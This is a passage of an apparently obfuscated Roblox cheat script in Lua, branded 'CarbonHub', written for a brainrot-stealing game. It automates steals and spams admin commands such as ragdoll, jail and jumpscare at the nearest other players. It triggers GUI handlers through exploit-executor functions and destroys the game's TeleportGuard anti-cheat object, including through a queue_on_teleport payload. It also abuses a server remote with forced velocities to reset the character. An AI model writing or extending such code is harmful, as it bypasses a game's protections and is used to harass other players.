        camera4.CFrame = CFrame.lookAt(v_753, v_753 + unit4)
      end
      trackConnection2(proximityPromptService.PromptButtonHoldBegan:Connect(function(p_452, p_453)
        if p_453 and p_453 ~= localPlayer2 or not fn_117(p_452) then
          return
        end
        if localPlayer2:GetAttribute("Stealing") ~= nil then
          return
        end
        if
          (settings.autoGiantPotion and localPlayer2:GetAttribute("GiantPotion") == nil)
          or settings._c0ce5e59534c
        then
          local holdDuration = p_452.HoldDuration
          if not holdDuration or holdDuration <= 0 then
            holdDuration = 1.5
          end
          local startedAt11 = os.clock()
          local flag_41 = true
          local connection5 = p_452.PromptButtonHoldEnded:Connect(function()
            flag_41 = false
          end)
          task.spawn(function()
            local leadTime = settings._c0ce5e59534c and 0.25 or 0.05
            while true do
              local v_754 = flag_41
              if flag_41 then
                local v_755 = math.max(0.05, holdDuration - leadTime)
                v_754 = os.clock() - startedAt11 < v_755
              end
              if v_754 then
                task.wait()
                continue
              end
              break
            end
            if connection5 then
              connection5:Disconnect()
              connection5 = nil
            end
            if
              flag_41
              and localPlayer2:GetAttribute("Stealing") == nil
              and actions.canUseStealTech(p_452)
              and (
                settings._c0ce5e59534c
                or (settings.autoGiantPotion and localPlayer2:GetAttribute("GiantPotion") == nil)
              )
            then
              actions._cf235()
            end
          end)
        end
      end))
      trackConnection2(proximityPromptService.PromptTriggered:Connect(function(p_454, p_455)
        if p_455 ~= localPlayer2 or not fn_117(p_454) then
          return
        end
        if localPlayer2:GetAttribute("Stealing") ~= nil then
          return
        end
        if
          actions.canUseStealTech(p_454)
          and (
            settings._c0ce5e59534c
            or (settings.autoGiantPotion and localPlayer2:GetAttribute("GiantPotion") == nil)
          )
        then
          actions._cf235()
        end
      end))
    end
    state2.cmdCdEnd = {}
    state2.cmdList = {
      "balloon",
      "tiny",
      "ragdoll",
      "control",
      "inverse",
      "jail",
      "jumpscare",
      "nightvision",
      "ragdoll",
      "rocket",
    }
    state2.cmdCd = {}
    state2.cmdDescs = {}
    if type(settings._987296024612) ~= "table" then
      settings._987296024612 = {}
    end
    do
      local v_760 = nil
      local v_761 = nil
      local v_762 = nil
      local v_763 = nil
      local tbl_92 = {}
      local tbl_93 = {}
      local tbl_94 = {}
      local function fn_183(p_456, p_457)
        if v_760 and p_456 and p_457 > 0 then
          v_760(p_456, p_457)
        end
      end
      local function fn_184()
        local playerGui2 = localPlayer2:FindFirstChild("PlayerGui")
        if
          not (
            playerGui2
            and v_762
            and v_762:IsDescendantOf(playerGui2)
            and v_763
            and v_763:IsDescendantOf(playerGui2)
          )
        then
          playerGui2 = playerGui2 and playerGui2:FindFirstChild("AdminPanel")
          playerGui2 = playerGui2 and playerGui2:FindFirstChild("AdminPanel")
          local v_764 = playerGui2 and playerGui2:FindFirstChild("Content")
          playerGui2 = playerGui2 and playerGui2:FindFirstChild("Profiles")
          v_764 = v_764 and v_764:FindFirstChild("ScrollingFrame")
          playerGui2 = playerGui2 and playerGui2:FindFirstChild("ScrollingFrame")
          if v_764 ~= v_762 then
            v_762 = v_764
            if v_764 then
              trackConnection2(v_764.ChildAdded:Connect(function(p_458)
                fn_183(p_458, (state2.cmdCdEnd[p_458.Name] or 0) - tick())
              end))
            end
          end
          if playerGui2 ~= v_763 then
            v_763 = playerGui2
            if playerGui2 then
              trackConnection2(playerGui2.ChildAdded:Connect(function(p_459)
                fn_183(p_459, (tbl_94[p_459.Name] or 0) - tick())
              end))
            end
          end
        end
        return v_762, v_763
      end
      local function fn_185(p_460)
        if not (p_460 and p_460:GetAttribute("OnCooldown")) then
          return 0
        end
        local timer = p_460:FindFirstChild("Timer")
        return math.max(0.001, timer and tonumber(timer.Text:match("^(%d+)s$")) or 0)
      end
      actions._cf273 = function(p_461)
        local v_765 = fn_184()
        v_765 = v_765 and v_765:FindFirstChild(p_461)
        return math.max(0, (state2.cmdCdEnd[p_461] or 0) - tick(), fn_185(v_765))
      end
      task.spawn(function()
        local function fn_186()
          local v_766 = require(replicatedStorage.Datas.AdminCommands)
          for k_40, el_102 in pairs(v_766) do
            state2.cmdCd[k_40] = tonumber(el_102.cooldown)
            local v_767 = el_102.Description or el_102.description or el_102.Desc
            local str_28 = "string"
            if type(v_767) == str_28 and #v_767 > 0 then
              state2.cmdDescs[k_40] = v_767:lower()
            end
          end
          v_761 = require(replicatedStorage.Packages.FFlags)
          for _, el_103 in pairs(v_331(require(replicatedStorage.Controllers.AdminPanelController).Start)) do
            local str_29 = "function"
            if type(el_103) == str_29 and debug.info(el_103, "n") == "PlaceOnCooldown" then
              v_760 = el_103
              break
            end
          end
          fn_184()
        end
        fn_186()
      end)
      --// Admin command spammer dispatch
      local apFireBtn = function(btn)
        if not btn then
          return false
        end
        if not btn:IsA("GuiButton") then
          btn = btn:FindFirstChildWhichIsA("GuiButton", true)
          if not btn then
            return false
          end
        end
        if type(firesignal) == "function" then
          pcall(firesignal, btn.Activated)
          pcall(firesignal, btn.MouseButton1Click)
          return true
        end
        if type(getconnections) == "function" then
          local fired = false
          for _, sig in ipairs({ btn.Activated, btn.MouseButton1Click }) do
            local ok, conns = pcall(getconnections, sig)
            if ok and conns then
              for _, c in ipairs(conns) do
                if type(c.Function) == "function" then
                  fired = true
                  task.spawn(c.Function)
                end
              end
            end
          end
          return fired
        end
        return false
      end
      local apFrames = function()
        local pg = localPlayer2:FindFirstChild("PlayerGui")
        local ap = pg and pg:FindFirstChild("AdminPanel")
        local inner = ap and ap:FindFirstChild("AdminPanel")
        local content = inner and inner:FindFirstChild("Content")
        local profiles = inner and inner:FindFirstChild("Profiles")
        if not content or not profiles then
          return nil, nil
        end
        return content:FindFirstChild("ScrollingFrame"), profiles:FindFirstChild("ScrollingFrame")
      end
      actions._cf274 = function(target, cmd)
        if not running2 or not target or not target.Parent then
          return false
        end
        local csf, psf = apFrames()
        if not csf or not psf then
          return false
        end
        local cb = csf:FindFirstChild(cmd)
        if not cb then
          for _, ch in ipairs(csf:GetChildren()) do
            if ch:IsA("GuiButton") then
              local t = ch:FindFirstChildWhichIsA("TextLabel")
              local btnName = t and t.Text or ch.Name
              if btnName:lower() == cmd:lower() or btnName:lower():find(cmd:lower(), 1, true) then
                cb = ch
                break
              end
            end
          end
        end
        local pb = psf:FindFirstChild(target.Name)
        if not pb then
          for _, ch in ipairs(psf:GetChildren()) do
            if ch:IsA("GuiButton") then
              local nl = ch:FindFirstChildWhichIsA("TextLabel")
              if nl and (nl.Text == target.Name or nl.Text == target.DisplayName) then
                pb = ch
                break
              end
            end
          end
        end
        if not cb or not pb then
          return false
        end
        apFireBtn(cb)
        apFireBtn(pb)
        if state2.cmdCdRefresh then
          state2.cmdCdRefresh()
        end
        return true
      end
    end
    actions._cf271 = function(p_469, p_470)
      local str_30 = "table"
      if type(p_470) ~= str_30 then
        return
      end
      for idx_40 = 1, #p_470 do
        actions._cf274(p_469, p_470[idx_40])
      end
    end
    actions._cf275 = function(target12)
      local character18 = localPlayer2.Character
      local v_786 = character18 and character18:FindFirstChildOfClass("Humanoid")
      local backpack9 = localPlayer2:FindFirstChild("Backpack")
      local v_787 = character18 and character18:FindFirstChild("Laser Cape")
        or backpack9 and backpack9:FindFirstChild("Laser Cape")
      if not (v_787 and v_787:IsA("Tool") and v_786 and target12 and target12.Parent) then
        return
      end
      if not actions.equipTool(v_786, v_787) then
        return
      end
      if v_787.Parent ~= character18 then
        return
      end
      local playerMouse2 = state2.playerMouse
      if type(playerMouse2) == "table" then
        playerMouse2.Hit = CFrame.new(target12.Position)
        playerMouse2.Target = target12
      end
      actions.activateTool(v_787)
    end
    do
      local function clearTeleportGuard(inst)
        if inst and inst.Name == "TeleportGuard" then
          pcall(function()
            inst:Destroy()
          end)
        end
      end
      local rf = services.ReplicatedFirst
      if rf then
        for _, v in ipairs(rf:GetDescendants()) do
          clearTeleportGuard(v)
        end
        trackConnection2(rf.DescendantAdded:Connect(clearTeleportGuard))
      end
      local guardQueuePayload = [[
local RF = game:GetService("ReplicatedFirst")
local function clearGuard(inst)
  if inst.Name == "TeleportGuard" then
    pcall(function() inst:Destroy() end)
  end
end
for _, v in ipairs(RF:GetDescendants()) do clearGuard(v) end
RF.DescendantAdded:Connect(clearGuard)
]]
      actions._cf276 = function()
        local placeId = game.PlaceId
        local jobId = game.JobId
        if rf then
          for _, v in ipairs(rf:GetDescendants()) do
            clearTeleportGuard(v)
          end
        end
        local okExp = pcall(function()
          local expSvc = services.ExperienceService
          local payload = { placeId = placeId }
          if type(jobId) == "string" and jobId ~= "" then
            payload.gameInstanceId = jobId
          end
          expSvc:LaunchExperience(payload)
        end)
        if okExp then
          return
        end
        local deepLink = (type(jobId) == "string" and jobId ~= "")
            and string.format("roblox://experiences/start?placeId=%.0f&gameInstanceId=%s", math.floor(placeId), jobId)
          or string.format("roblox://experiences/start?placeId=%.0f", math.floor(placeId))
        local okLink = pcall(function()
          services.LinkingService:OpenUrl(deepLink)
        end)
        if okLink then
          return
        end
        local qFn = (type(queue_on_teleport) == "function" and queue_on_teleport)
          or (type(queueonteleport) == "function" and queueonteleport)
          or (type(syn) == "table" and type(syn.queue_on_teleport) == "function" and syn.queue_on_teleport)
          or (type(fluxus) == "table" and type(fluxus.queue_on_teleport) == "function" and fluxus.queue_on_teleport)
        if qFn then
          pcall(qFn, guardQueuePayload)
        end
        if type(jobId) == "string" and jobId ~= "" then
          pcall(function()
            services.TeleportService:TeleportToPlaceInstance(placeId, jobId, localPlayer2)
          end)
        else
          pcall(function()
            services.TeleportService:Teleport(placeId, localPlayer2)
          end)
        end
      end
    end
    actions._cf277 = function()
      actions._cf274(localPlayer2, "ragdoll")
    end
    actions.isGiantPotionOnCooldown = function(tool)
      if tool then
        local cdTime = tool:GetAttribute("CooldownTime")
        if type(cdTime) == "number" and cdTime > 0 then
          return true
        end
        local cdUntil = tool:GetAttribute("CooldownUntil")
        if type(cdUntil) == "number" and world2:GetServerTimeNow() < cdUntil then
          return true
        end
      end
      local pg = localPlayer2:FindFirstChild("PlayerGui")
      local bpGui = pg and pg:FindFirstChild("BackpackGui")
      if bpGui then
        for _, v in ipairs(bpGui:GetDescendants()) do
          if v.Name == "ToolName" and v:IsA("TextLabel") and v.Text == "Giant Potion" then
            local icon = v.Parent and v.Parent:FindFirstChild("Icon")
            local cd = icon and icon:FindFirstChild("CooldownTextLabel")
            if cd and cd:IsA("TextLabel") and cd.Visible then
              return true
            end
            break
          end
        end
      end
      return false
    end
    actions.ragdollAction = function()
      if localPlayer2:GetAttribute("Stealing") ~= nil then
        return
      end
      local now = os.clock()
      if now - (state2.ragdollTechLastAt or 0) < 2.5 then
        return
      end
      if actions._cf273 and actions._cf273("ragdoll") > 0 then
        return
      end
      local character19 = localPlayer2.Character
      local v_788 = character19 and character19:FindFirstChildOfClass("Humanoid")
      local backpack10 = localPlayer2:FindFirstChild("Backpack")
      local v_789 = character19 and character19:FindFirstChild("Giant Potion")
        or backpack10 and backpack10:FindFirstChild("Giant Potion")
      if not (character19 and v_788 and v_789) then
        return
      end
      if localPlayer2:GetAttribute("BlockTools") == true or (actions._cf231 and actions._cf231() > 0) then
        return
      end
      if not v_789.Enabled or not actions._cf198(character19, v_789) then
        return
      end
      if localPlayer2:GetAttribute("GiantPotion") == nil then
        if actions.isGiantPotionOnCooldown(v_789) then
          return
        end
        if not actions.equipTool(v_788, v_789) then
          return
        end
        if not actions.activateTool(v_789) then
          return
        end
        local v_790 = coroutine.running()
        local flag_43 = false
        local v_791 = nil
        local function fn_192()
          if flag_43 then
            return
          end
          flag_43 = true
          if v_791 then
            v_791:Disconnect()
          end
          task.spawn(v_790)
        end
        v_791 = trackConnection2(localPlayer2:GetAttributeChangedSignal("GiantPotion"):Connect(function()
          if localPlayer2:GetAttribute("GiantPotion") ~= nil then
            fn_192()
          end
        end))
        task.delay(0.8, fn_192)
        coroutine.yield()
        if localPlayer2:GetAttribute("GiantPotion") == nil then
          return
        end
      end
      state2.ragdollTechLastAt = os.clock()
      actions._cf277()
    end
    actions.ragdollAction = profiler:Wrap("Ragdoll action", actions.ragdollAction, "elapsed")
    local tbl_95
    do
      local tbl_96 = {}
      tbl_95 = {}
      state2.inBase = {}
      state2.plrMoving = {}
      state2.moveSeen = setmetatable({}, { __mode = "k" })
      actions._cf278 = function()
        local v_792 = actions._cf207()[1]
        if not v_792 then
          return nil
        end
        local stealHitbox = v_792:FindFirstChild("StealHitbox")
        if stealHitbox and stealHitbox:IsA("BasePart") then
          return stealHitbox.Position
        end
        local plotSign3 = v_792:FindFirstChild("PlotSign")
        if plotSign3 and plotSign3:IsA("BasePart") then
          return plotSign3.Position
        end
        local flag_44 = true
        local getGetPivot2 = function()
          return v_792:GetPivot()
        end
        local v_793 = getGetPivot2()
        if flag_44 and v_793 then
          return v_793.Position
        end
        return nil
      end
      local enemyRankRebuild = profiler:Wrap("Enemy rank rebuild", function()
        local v_794 = actions.getCharacterRoot()
        if not v_794 then
          tbl_96 = {}
          tbl_95 = {}
          return
        end
        local v_795 = actions._cf278()
        local tbl_97 = {}
        local tbl_98 = {}
        local position25 = v_794.Position
        local inBase2 = state2.inBase
        for _, el_104 in ipairs(players2:GetPlayers()) do
          if el_104 ~= localPlayer2 and el_104.Character then
            local humanoidRootPart2 = el_104.Character:FindFirstChild("HumanoidRootPart")
            local humanoid5 = el_104.Character:FindFirstChildOfClass("Humanoid")
            if humanoidRootPart2 and humanoid5 and humanoid5.Health > 0 then
              tbl_97[#tbl_97 + 1] =
                { plr = el_104, d = (position25 - humanoidRootPart2.Position).Magnitude }
              if inBase2[el_104] then
                tbl_98[#tbl_98 + 1] = {
                  plr = el_104,
                  d = v_795 and (v_795 - humanoidRootPart2.Position).Magnitude or 0,
                }
              end
            end
          end
        end
        table.sort(tbl_97, function(p_471, p_472)
          return p_471.d < p_472.d
        end)
        local tbl_99 = {}
        for idx_41 = 1, #tbl_97 do
          tbl_99[idx_41] = tbl_97[idx_41].plr
        end
        tbl_96 = tbl_99
        table.sort(tbl_98, function(p_473, p_474)
          return p_473.d < p_474.d
        end)
        local tbl_100 = {}
        for idx_42 = 1, #tbl_98 do
          tbl_100[idx_42] = tbl_98[idx_42].plr
        end
        tbl_95 = tbl_100
      end, "elapsed")
      task.spawn(function()
        while running2 do
          enemyRankRebuild()
          task.wait(0.1)
        end
      end)
      local v_796 = nil
      local v_797 = -1
      local function fn_193()
        if not (v_796 and v_796.Parent) then
          local startedAt12 = os.clock()
          if startedAt12 - v_797 < 0.5 then
            return nil
          end
          v_797 = startedAt12
          local v_798 = actions._cf207()[1]
          v_798 = v_798 and v_798:FindFirstChild("StealHitbox")
          v_796 = v_798 and v_798:IsA("BasePart") and v_798 or nil
          if not v_796 then
            return nil
          end
        end
        local size10 = v_796.Size
        return v_796.CFrame, size10.X * 0.5, size10.Z * 0.5
      end
      local heartbeat4 = runService3.Heartbeat
      local connect5 = heartbeat4.Connect
      local baseIntrusion = profiler:Wrap("Base intrusion", function()
        if not running2 then
          return
        end
        local v_799, v_800, v_801 = fn_193()
        local inBase3 = state2.inBase
        local tbl_101 = {}
        local tbl_102 = {}
        local startedAt13 = os.clock()
        local moveSeen2 = state2.moveSeen
        for _, el_105 in ipairs(state2.cachedPlayers) do
          if el_105 ~= localPlayer2 then
            local character20 = el_105.Character
            local v_802 = character20 and character20:FindFirstChild("HumanoidRootPart")
            if v_802 then
              local assemblyLinearVelocity = v_802.AssemblyLinearVelocity
              local humanoid6 = character20:FindFirstChildOfClass("Humanoid")
              if
                assemblyLinearVelocity.X * assemblyLinearVelocity.X
                    + assemblyLinearVelocity.Z * assemblyLinearVelocity.Z
                  > 4
                or humanoid6 and humanoid6.MoveDirection.Magnitude > 0.05
              then
                moveSeen2[el_105] = startedAt13
                tbl_102[el_105] = true
              else
                local v_803 = moveSeen2[el_105]
                tbl_102[el_105] = v_803 ~= nil and startedAt13 - v_803 < 1.5
              end
              if v_799 and (not humanoid6 or humanoid6.Health > 0) then
                local v_804 = v_799:PointToObjectSpace(v_802.Position)
                if math.abs(v_804.X) <= v_800 and math.abs(v_804.Z) <= v_801 then
                  tbl_101[el_105] = true
                end
              end
            end
          end
        end
        local flag_45 = false
        for k_41 in pairs(tbl_101) do
          if not inBase3[k_41] then
            flag_45 = true
            break
          end
        end
        if not flag_45 then
          for k_42 in pairs(inBase3) do
            if not tbl_101[k_42] then
              flag_45 = true
              break
            end
          end
        end
        local v_805 = state2
        state2.inBase = tbl_101
        v_805.plrMoving = tbl_102
        if flag_45 then
          if state2.apRefresh then
            state2.apRefresh()
          end
          if state2.asRefresh then
            state2.asRefresh()
          end
          if state2.intruderPush then
            state2.intruderPush()
          end
          if state2.intruderScanNow then
            state2.intruderScanNow()
          end
        end
      end, "elapsed")
      trackConnection2(connect5(heartbeat4, baseIntrusion))
      actions.enemyRanking = function(p_475)
        local tbl_103 = {}
        local min2 = math.min
        local v_806 = p_475 or 2
        for idx_43 = 1, min2(v_806, #tbl_96) do
          tbl_103[idx_43] = tbl_96[idx_43]
        end
        return tbl_103
      end
    end
    actions.enemyRanking = profiler:Wrap("Enemy ranking", actions.enemyRanking, "elapsed")
    local num_59 = 0
    actions.adminDispatch = function(p_476, p_477)
      if tick() - num_59 < 0.1 then
        return
      end
      if p_476 then
        local v_807 = actions.enemyRanking(p_477 or 1)
        if #v_807 == 0 then
          return
        end
        num_59 = tick()
        for _, el_106 in ipairs(v_807) do
          actions._cf271(el_106, p_476)
        end
      else
        local v_808 = actions.enemyRanking(2)
        if #v_808 == 0 then
          return
        end
        num_59 = tick()
        if v_808[1] then
          actions._cf271(v_808[1], settings.spam1Cmds)
        end
        if v_808[2] then
          actions._cf271(v_808[2], settings.spam2Cmds)
        end
      end
    end
    actions.adminDispatch = profiler:Wrap("Admin dispatch", actions.adminDispatch, "elapsed")
    actions._cf269 = function(p_478)
      state2.steal.active = true
      state2.steal.name = p_478
      state2.steal.startedAt = tick()
    end
    actions._cf272 = function()
      state2.steal.active = false
    end
    do
      local flag_46 = false
      actions._cf279 = 272
      actions._cf280 = function()
        local startedAt14 = os.clock()
        if actions._cf281 and startedAt14 - actions._cf281 < 1 then
          return actions._cf282 == true
        end
        local flag_47 = false
        local v_809 = actions
        actions._cf281 = startedAt14
        v_809._cf282 = flag_47
        return flag_47
      end
      local rec_52 = nil
      local function fn_194(p_479, p_480)
        local camera5 = p_479.camera
        if not camera5 or not camera5.Parent then
          return
        end
        if p_480 then
          camera5.CameraSubject = p_480
        elseif p_479.subject and p_479.subject.Parent then
          camera5.CameraSubject = p_479.subject
        end
        camera5.CameraType = p_479.cameraType
      end
      actions._cf283 = function(p_481)
        if not rec_52 then
          return
        end
        local v_810 = rec_52
        rec_52 = nil
        runService3:UnbindFromRenderStep("CarbonHubResetCamera")
        fn_194(v_810, p_481)
      end
      actions._cf284 = function(p_482)
        local camera6 = world2.CurrentCamera
        if rec_52 or not p_482 or not camera6 then
          return
        end
        rec_52 = {
          character = p_482,
          camera = camera6,
          cframe = camera6.CFrame,
          focus = camera6.Focus,
          cameraType = camera6.CameraType,
          subject = camera6.CameraSubject,
        }
        camera6.CameraType = Enum.CameraType.Scriptable
        runService3:BindToRenderStep("CarbonHubResetCamera", Enum.RenderPriority.Last.Value, function()
          if not running2 then
            actions._cf283()
            return
          end
          local v_811 = rec_52
          if not v_811 then
            return
          end
          local camera7 = world2.CurrentCamera
          if camera7 ~= v_811.camera then
            fn_194(v_811)
            v_811.camera = camera7
            if camera7 then
              local cameraSubject = camera7.CameraSubject
              v_811.cameraType = camera7.CameraType
              v_811.subject = cameraSubject
            end
          end
          local character21 = localPlayer2.Character
          local v_812 = character21
            and character21 ~= v_811.character
            and character21:FindFirstChildOfClass("Humanoid")
          if camera7 and character21 and character21.Parent and v_812 and v_812.Health > 0 then
            actions._cf283(v_812)
            return
          end
          if camera7 then
            camera7.CameraType = Enum.CameraType.Scriptable
            local focus2 = v_811.focus
            camera7.CFrame = v_811.cframe
            camera7.Focus = focus2
          end
        end)
      end
      actions._cf255 = function()
        local now = os.clock()
        if flag_46 or (now - (state2.lastResetAt or 0) < 1.5) then
          return
        end
        local character22 = localPlayer2.Character
        local v_813 = character22 and character22:FindFirstChildOfClass("Humanoid")
        if
          not character22
          or character22 == state2.lastResetChar
          or (v_813 and (v_813.Health <= 0 or v_813:GetState() == Enum.HumanoidStateType.Dead))
        then
          return
        end
        flag_46 = true
        state2.lastResetAt = now
        state2.lastResetChar = character22
        state2.ragdollArmed = false
        actions._cf284(character22)
        actions._cf199(true)
        task.spawn(actions._cf242)
        local resetRemote2 = state2.resetRemote
        if not (resetRemote2 and resetRemote2.Parent) then
          local v_818 = tbl_55.get("Heartbeat", "RemoteEvent")
          state2.resetRemote = v_818
          resetRemote2 = v_818
        end
        local v_814 = tonumber(actions._cf279) or 272
        local v_815 = string.pack("<ff", v_814, v_814)
        local position26 = Vector3.new(9999999999, 9999998, 99999999)
        if resetRemote2 then
          pcall(function()
            resetRemote2:FireServer(v_815)
          end)
        end
        local firstHrp = character22 and character22:FindFirstChild("HumanoidRootPart")
        if firstHrp and firstHrp.Parent then
          firstHrp.AssemblyLinearVelocity = position26
        end
        local v_816 = os.clock() + 3
        local steppedConn = runService3.Stepped:Connect(function()
          if
            localPlayer2.Character ~= character22
            or (v_813 and (v_813.Health <= 0 or v_813:GetState() == Enum.HumanoidStateType.Dead))
          then
            return
          end
          local hrp = character22 and character22:FindFirstChild("HumanoidRootPart")
          if hrp and hrp.Parent then
            hrp.AssemblyLinearVelocity = position26
          end
        end)
        while
          localPlayer2.Character == character22
          and (not v_813 or (v_813.Health > 0 and v_813:GetState() ~= Enum.HumanoidStateType.Dead))
          and os.clock() < v_816
        do
          if not (resetRemote2 and resetRemote2.Parent) then
            local v_818 = tbl_55.get("Heartbeat", "RemoteEvent")
            state2.resetRemote = v_818
            resetRemote2 = v_818
          end
          if resetRemote2 then
            pcall(function()
              resetRemote2:FireServer(v_815)
            end)
          end
          local v_819 = character22 and character22:FindFirstChild("HumanoidRootPart")
          if v_819 and v_819.Parent then
            v_819.AssemblyLinearVelocity = position26
          end
          runService3.Heartbeat:Wait()
        end
        if steppedConn then
          steppedConn:Disconnect()
        end
        actions._cf199(false)
        state2.lastResetAt = os.clock()
        local v_821 = localPlayer2.Character == character22 and character22 and character22.Parent
        if v_821 then
          v_821 = not v_813
          if not v_821 then
            v_821 = v_813.Health > 0
            if v_821 then
              local dead2 = Enum.HumanoidStateType.Dead
              v_821 = v_813:GetState() ~= dead2
            end
          end
        end
        if v_821 then
          if v_813 and v_813.Parent then
            v_813.PlatformStand = false
          end
          actions._cf283()
          state2.lastResetChar = nil
        else
          pcall(function()
            localPlayer2:SetAttribute("Ragdoll", false)
            localPlayer2:SetAttribute("RagdollEndTime", 0)
          end)
          state2.ragUntil = 0
          state2.ragWindow = 0
        end
        flag_46 = false
      end
      task.spawn(function()
        if not (state2.resetRemote and state2.resetRemote.Parent) then
          local remote = tbl_55.wait("Heartbeat", "RemoteEvent", 20, 0.25)
          if remote then
            state2.resetRemote = remote
          end
        end
      end)
    end
    task.spawn(function()
      local flag_48 = false
      local num_61 = 0
      while running2 do
        if actions._cf212() then
          local startedAt15 = os.clock()
          if state2.brDirty or not flag_48 or startedAt15 - num_61 >= 0.05 then
            state2.brDirty = false
            local function fn_196()
              state2.brainrots = actions.scanner()
              local num_62 = 0
              for k_43, el_107 in ipairs(state2.brainrots) do
                num_62 = (
                  num_62 * 131
                  + (tonumber(el_107.index) or 0) * 7
                  + k_43
                  + #tostring(el_107.mutation or "")
                ) % 1000000007
              end
              state2.brVer = num_62
              state2.nearestCache = nil
              state2.byPrompt = {}
              for _, el_108 in ipairs(state2.brainrots) do
                if el_108.prompt then
                  state2.byPrompt[el_108.prompt] = el_108
                end
              end
            end
            fn_196()
            flag_48 = true
            num_61 = startedAt15
          end
          runService3.Heartbeat:Wait()
        else
          if flag_48 then
            state2.brainrots = {}
            state2.brVer = 0
            state2.byPrompt = {}
            state2.nearestCache = nil
            flag_48 = false
          end
          task.wait(0.5)
        end
      end
    end)
    local tbl_104 = {}
    task.spawn(function()
      while running2 do
        if not actions._cf225() then
          task.wait(0.25)
        else
          task.wait(0.01)
          if running2 and actions._cf225() and not flag_27 then
            local binding4 = nil
            local function fn_198()
              local v_822 = actions.targetSelection()
              if not v_822 or not v_822.prompt or not v_822.prompt.Parent then
                return
              end
              local v_823 = actions.getCharacterRoot()
              local v_824 = fn_118(v_822.prompt)
              if not v_823 or not v_824 then
                return
              end
              local v_825 = not settings.publicMethodGrab
              if v_825 then
                v_825 = (v_823.Position - v_824).Magnitude > 999
              end
              if v_825 then
                return
              end
              if
                settings.autoStealPriority
                and not settings.publicMethodGrab
                and not settings.defenderBypassGrab
              then
                binding4 = {
                  target = v_822,
                  key = actions._cf217(v_822),
                  char = localPlayer2.Character,
                  owned = actions._cf223(v_822),
                  confirmed = false,
                  before = localPlayer2:GetAttribute("Stealing"),
                }
                local before2 = binding4.before
                binding4.conn = localPlayer2:GetAttributeChangedSignal("Stealing"):Connect(function()
                  local v_826 = localPlayer2:GetAttribute("Stealing")
                  if localPlayer2.Character == binding4.char and v_826 ~= nil and v_826 ~= before2 then
                    binding4.confirmed = true
                  end
                  before2 = v_826
                end)
                state2.priorityAttempt = binding4
              end
              actions._cf269(v_822.displayName)
              local v_827 = actions.autoSteal(v_822.prompt)
              if not flag_27 then
                actions._cf272()
              end
              local v_828 = binding4
              if not binding4 then
                v_827 = v_828
              end
              if v_827 and not tbl_104[binding4.key] then
                binding4.tracking = true
                tbl_104[binding4.key] = binding4
                task.spawn(function()
                  local function fn_197()
                    local w10 = tick() + 2
                    while true do
                      local w5 = localPlayer2:GetAttribute("Stealing")
                      if w5 ~= nil and w5 ~= binding4.before then
                        binding4.confirmed = true
                      end
                      if not binding4.confirmed then
                        task.wait(0.05)
                        if
                          not (
                            not running2
                            or not settings.autoStealPriority
                            or localPlayer2.Character ~= binding4.char
                            or tick() >= w10
                          )
                        then
                          continue
                        end
                      end
                      break
                    end
                    if binding4.confirmed then
                      while
                        running2
                        and settings.autoStealPriority
                        and localPlayer2.Character == binding4.char
                        and localPlayer2:GetAttribute("Stealing") ~= nil
                      do
                        task.wait(0.05)
                      end
                      local w5_2 = tick() + 2
                      while true do
                        local w7 = running2
                          and settings.autoStealPriority
                          and localPlayer2.Character == binding4.char
                        if w7 then
                          local w8 = binding4.owned
                          w7 = actions._cf223(binding4.target) <= w8
                        end
                        if w7 and not actions._cf222(binding4.target) and tick() < w5_2 then
                          task.wait(0.05)
                          continue
                        end
                        break
                      end
                      if running2 then
                        actions._cf229(binding4)
                      end
                    end
                  end
                  fn_197()
                  if binding4.conn then
                    binding4.conn:Disconnect()
                  end
                  if tbl_104[binding4.key] == binding4 then
                    tbl_104[binding4.key] = nil
                  end
                end)
              end
            end
            local attemptOk, attemptError = pcall(fn_198)
            if not attemptOk then
              state2.lastStealError = attemptError
            end
            if binding4 and not binding4.tracking and binding4.conn then
              binding4.conn:Disconnect()
            end
            if state2.priorityAttempt == binding4 then
              state2.priorityAttempt = nil
            end
            actions._cf272()
          end
        end
      end
    end)
    task.spawn(function()
      while running2 do
        if localPlayer2:GetAttribute("BackroomsEventSpeed") ~= 250 then
          local function fn_199()
            localPlayer2:SetAttribute("BackroomsEventSpeed", 250)
          end
          fn_199()
        end
        task.wait(0.5)
      end
    end)
    --// Carpet velocity controller
    do
      local carpetDestroy = { FlightHold = true, FlightPower = true, FlightSpin = true }
      local carpetChar, carpetHrp, carpetHum, carpetTool, carpetWatch
      local carpetEquipAt = 0
      local function sweepCarpet()
        if not carpetHrp then
          return
        end
        for _, obj in ipairs(carpetHrp:GetChildren()) do
          if carpetDestroy[obj.Name] then
            pcall(function()
              obj:Destroy()
            end)
          end
        end
      end
      local function killSitAnim()
        if not carpetHum then
          return
        end
        for _, track in ipairs(carpetHum:GetPlayingAnimationTracks()) do
          if track.Name:lower():find("sit") then
            pcall(function()
              track:Stop()
            end)
          end
        end
      end
      local function resetCarpet()
        state2.carpetControlActive = false
        carpetTool = nil
        if carpetWatch then
          carpetWatch:Disconnect()
          carpetWatch = nil
        end
        carpetChar, carpetHrp, carpetHum = nil, nil, nil
      end
      local function carpetStep()
        if not settings.carpetOn or flag_35 or flag_27 then
          if state2.carpetControlActive or carpetChar then
            resetCarpet()
          end
          return
        end
        local character = localPlayer2.Character
        local hrp = character and character:FindFirstChild("HumanoidRootPart")
        local hum = character and character:FindFirstChildOfClass("Humanoid")
        if not (hrp and hum) or hum.Health <= 0 then
          resetCarpet()
          return
        end
        if character ~= carpetChar or hrp ~= carpetHrp then
          resetCarpet()
          carpetChar, carpetHrp, carpetHum = character, hrp, hum
          carpetWatch = hrp.ChildAdded:Connect(function(obj)
            if state2.carpetControlActive and carpetDestroy[obj.Name] then
              task.defer(function()
                pcall(function()
                  obj:Destroy()
                end)
              end)
            end
          end)
        end
        carpetHum = hum
        local tool = actions._cf240(character)
        if not tool then
          state2.carpetControlActive = false
          carpetTool = nil
          -- Reliability fix: when Carpet Speed is on and Auto Equip is enabled, re-equip the
          -- carpet ourselves (throttled) whenever it isn't equipped, so the feature re-engages
          -- on its own after a respawn / steal / tool swap instead of needing an off/on toggle.
          -- Skipped mid-steal so it doesn't interrupt a grab.
          if
            settings._0b0b102fa328
            and os.clock() >= carpetEquipAt
            and localPlayer2:GetAttribute("Stealing") == nil
          then
            carpetEquipAt = os.clock() + 0.3
            pcall(actions._cf242)
          end
          return
        end
        if tool ~= carpetTool then
          carpetTool = tool
          state2.carpetControlActive = true
          sweepCarpet()
          killSitAnim()
          pcall(function()
            tool:Activate()
          end)
          task.defer(function()
            if settings.carpetOn and carpetTool == tool and tool.Parent == character then
              pcall(function()
                tool:Activate()
